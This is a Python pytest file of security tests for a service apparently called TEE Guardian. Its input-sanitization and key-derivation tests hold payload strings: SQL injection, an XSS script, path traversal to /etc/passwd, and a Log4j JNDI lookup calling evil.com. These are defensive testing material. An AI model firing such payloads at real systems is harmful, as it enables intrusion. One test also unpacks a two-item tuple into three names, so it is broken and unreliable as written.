"""
Security boundary tests for TEE Guardian

Tests that verify security controls and boundary enforcement.
These tests validate that the system properly rejects invalid inputs,
enforces authentication, and protects against attacks.
"""

import requests
import time
import pytest
import base64
import json

# Single node for security testing
NODE_URL = "http://192.168.100.10:8443"


def test_invalid_quote_rejection():
    """System rejects malformed or invalid TDX quotes"""
    # Test with completely invalid quote
    invalid_quotes = [
        "",  # Empty quote
        "invalid_base64_!@#$",  # Invalid base64
        base64.b64encode(b"fake_quote_data").decode(),  # Valid base64, invalid quote
        "A" * 1000,  # Too short
        "A" * 10000,  # Too long
    ]
    
    for invalid_quote in invalid_quotes:
        response = requests.post(
            f"{NODE_URL}/verify", 
            json={
                "quote": invalid_quote,
                "verifier": "dcap"
            }, 
            timeout=10
        )
        # Should reject invalid quotes
        assert response.status_code in [400, 422], f"Should reject invalid quote: {invalid_quote[:50]}..."


def test_malformed_request_rejection():
    """System rejects malformed API requests"""
    # Test attestation endpoint with invalid requests
    invalid_requests = [
        {},  # Missing challenge
        {"challenge": ""},  # Empty challenge
        {"challenge": "A" * 10000},  # Challenge too long
        {"challenge": 12345},  # Wrong type
        {"invalid_field": "test"},  # Unknown field
    ]
    
    for invalid_request in invalid_requests:
        response = requests.post(
            f"{NODE_URL}/attest", 
            json=invalid_request, 
            timeout=10
        )
        assert response.status_code in [400, 422], f"Should reject invalid request: {invalid_request}"


def test_key_derivation_input_validation():
    """Key derivation properly validates inputs"""
    # Test with invalid key derivation requests
    invalid_requests = [
        {},  # Missing required fields
        {"namespace": ""},  # Empty namespace
        {"namespace": "test"},  # Missing key_type and key_id
        {"namespace": "test", "key_type": ""},  # Empty key_type
        {"namespace": "test", "key_type": "volume", "key_id": ""},  # Empty key_id
        {"namespace": "A" * 1000, "key_type": "volume", "key_id": "test"},  # Namespace too long
        {"namespace": "test", "key_type": "invalid_type", "key_id": "test"},  # Invalid key type
        {"namespace": "test/../../../etc", "key_type": "volume", "key_id": "test"},  # Path traversal attempt
        {"namespace": "test", "key_type": "volume", "key_id": "../../../secret"},  # Path traversal in key_id
    ]
    
    for invalid_request in invalid_requests:
        response = requests.post(
            f"{NODE_URL}/derive-key", 
            json=invalid_request, 
            timeout=10
        )
        assert response.status_code in [400, 422], f"Should reject invalid key request: {invalid_request}"


def test_certificate_request_validation():
    """Certificate authority validates CSR inputs"""
    # Test with invalid CSRs
    invalid_csrs = [
        "",  # Empty CSR
        "not_a_csr",  # Invalid format
        "-----BEGIN CERTIFICATE REQUEST-----\ninvalid_data\n-----END CERTIFICATE REQUEST-----",  # Invalid CSR data
        "A" * 100000,  # CSR too large
        "-----BEGIN CERTIFICATE-----\nMIICWjCCAUICAQAwFTETMBEGA1UEAwwKdGVzdA==\n-----END CERTIFICATE-----",  # Certificate instead of CSR
    ]
    
    for invalid_csr in invalid_csrs:
        response = requests.post(
            f"{NODE_URL}/ca/issue", 
            data=invalid_csr, 
            headers={"Content-Type": "application/pkcs10"},
            timeout=10
        )
        assert response.status_code in [400, 422], f"Should reject invalid CSR: {invalid_csr[:50]}..."


def test_rate_limiting_protection():
    """Rate limiting prevents DoS attacks"""
    # Make rapid requests to test rate limiting
    challenge = "rate_limit_test"
    
    # Make many requests quickly
    responses = []
    start_time = time.time()
    
    for i in range(20):  # Try 20 requests rapidly
        try:
            response = requests.post(
                f"{NODE_URL}/attest", 
                json={"challenge": f"{challenge}_{i}"}, 
                timeout=5
            )
            responses.append(response.status_code)
        except requests.RequestException:
            responses.append(0)  # Timeout or connection error
    
    end_time = time.time()
    duration = end_time - start_time
    
    # Should have some rate limiting (not all requests succeed)
    success_count = len([r for r in responses if r == 200])
    rate_limited_count = len([r for r in responses if r == 429])
    
    # Either rate limiting is working (429 responses) or requests are being throttled (slow responses)
    assert rate_limited_count > 0 or duration > 10, "Rate limiting should be active"


def test_authentication_enforcement():
    """Unauthorized requests are properly blocked"""
    # Test endpoints that should require authentication
    protected_endpoints = [
        ("/admin/config", "GET"),
        ("/admin/metrics", "GET"),
        ("/admin/shutdown", "POST"),
        ("/keys/admin", "GET"),
        ("/ca/admin/revoke", "POST"),
    ]
    
    for endpoint, method in protected_endpoints:
        try:
            if method == "GET":
                response = requests.get(f"{NODE_URL}{endpoint}", timeout=5)
            else:
                response = requests.post(f"{NODE_URL}{endpoint}", timeout=5)
            
            # Should require authentication
            assert response.status_code in [401, 403, 404], f"Endpoint {endpoint} should require auth"
        except requests.RequestException:
            # Connection error is also acceptable (endpoint might not exist)
            pass


def test_input_sanitization():
    """System sanitizes inputs to prevent injection attacks"""
    # Test SQL injection attempts (if applicable)
    injection_attempts = [
        "'; DROP TABLE users; --",
        "' OR '1'='1",
        "'; SELECT * FROM secrets; --",
        "<script>alert('xss')</script>",
        "../../etc/passwd",
        "${jndi:ldap://evil.com/a}",  # Log4j style injection
    ]
    
    for injection in injection_attempts:
        # Test in challenge field
        response = requests.post(
            f"{NODE_URL}/attest", 
            json={"challenge": injection}, 
            timeout=10
        )
        
        # Should either reject the input or sanitize it (not crash)
        assert response.status_code in [200, 400, 422], f"Should handle injection attempt: {injection}"
        
        if response.status_code == 200:
            # If accepted, verify the injection didn't work
            data = response.json()
            assert "quote" in data  # Normal response structure
            # The injection string should not appear in any system responses
            response_text = response.text.lower()
            assert "drop table" not in response_text
            assert "select *" not in response_text


def test_resource_exhaustion_protection():
    """System protects against resource exhaustion attacks"""
    # Test with very large payloads
    large_challenge = "A" * 1000000  # 1MB challenge
    
    response = requests.post(
        f"{NODE_URL}/attest", 
        json={"challenge": large_challenge}, 
        timeout=30
    )
    
    # Should reject overly large requests
    assert response.status_code in [400, 413, 422], "Should reject overly large requests"


def test_timing_attack_resistance():
    """System resists timing attacks on sensitive operations"""
    # Test key derivation timing consistency
    key_requests = [
        {"namespace": "timing_test", "key_type": "volume", "key_id": "key1"},
        {"namespace": "timing_test", "key_type": "volume", "key_id": "key2"},
        {"namespace": "timing_test", "key_type": "volume", "key_id": "key3"},
    ]
    
    timings = []
    for key_request in key_requests:
        start_time = time.time()
        response = requests.post(
            f"{NODE_URL}/derive-key", 
            json=key_request, 
            timeout=15
        )
        end_time = time.time()
        
        if response.status_code == 200:
            timings.append(end_time - start_time)
    
    if len(timings) >= 3:
        # Timing should be relatively consistent (within reasonable bounds)
        avg_timing = sum(timings) / len(timings)
        max_deviation = max(abs(t - avg_timing) for t in timings)
        
        # Allow for some variation but not extreme differences
        assert max_deviation < avg_timing * 2, "Timing should be relatively consistent"


def test_error_information_disclosure():
    """System doesn't leak sensitive information in error messages"""
    # Test various error conditions
    error_requests = [
        (f"{NODE_URL}/nonexistent", "GET"),
        (f"{NODE_URL}/attest", "POST", {"invalid": "data"}),
        (f"{NODE_URL}/derive-key", "POST", {"namespace": "../../../etc"}),
    ]
    
    for url, method, data in error_requests:
        try:
            if method == "GET":
                response = requests.get(url, timeout=5)
            else:
                response = requests.post(url, json=data, timeout=5)
            
            # Check that error messages don't leak sensitive info
            response_text = response.text.lower()
            
            # Should not contain sensitive paths or internal details
            sensitive_patterns = [
                "/etc/passwd",
                "/root/",
                "internal error",
                "stack trace",
                "database error",
                "sql error",
                "connection string",
                "private key",
                "secret",
            ]
            
            for pattern in sensitive_patterns:
                assert pattern not in response_text, f"Error message should not contain: {pattern}"
                
        except requests.RequestException:
            # Connection errors are acceptable
            pass


def test_secure_headers():
    """System returns appropriate security headers"""
    response = requests.get(f"{NODE_URL}/health", timeout=5)
    
    if response.status_code == 200:
        headers = response.headers
        
        # Check for important security headers
        security_headers = [
            "X-Content-Type-Options",
            "X-Frame-Options", 
            "X-XSS-Protection",
            "Strict-Transport-Security",
        ]
        
        # At least some security headers should be present
        present_headers = [h for h in security_headers if h in headers]
        assert len(present_headers) > 0, "Should have some security headers"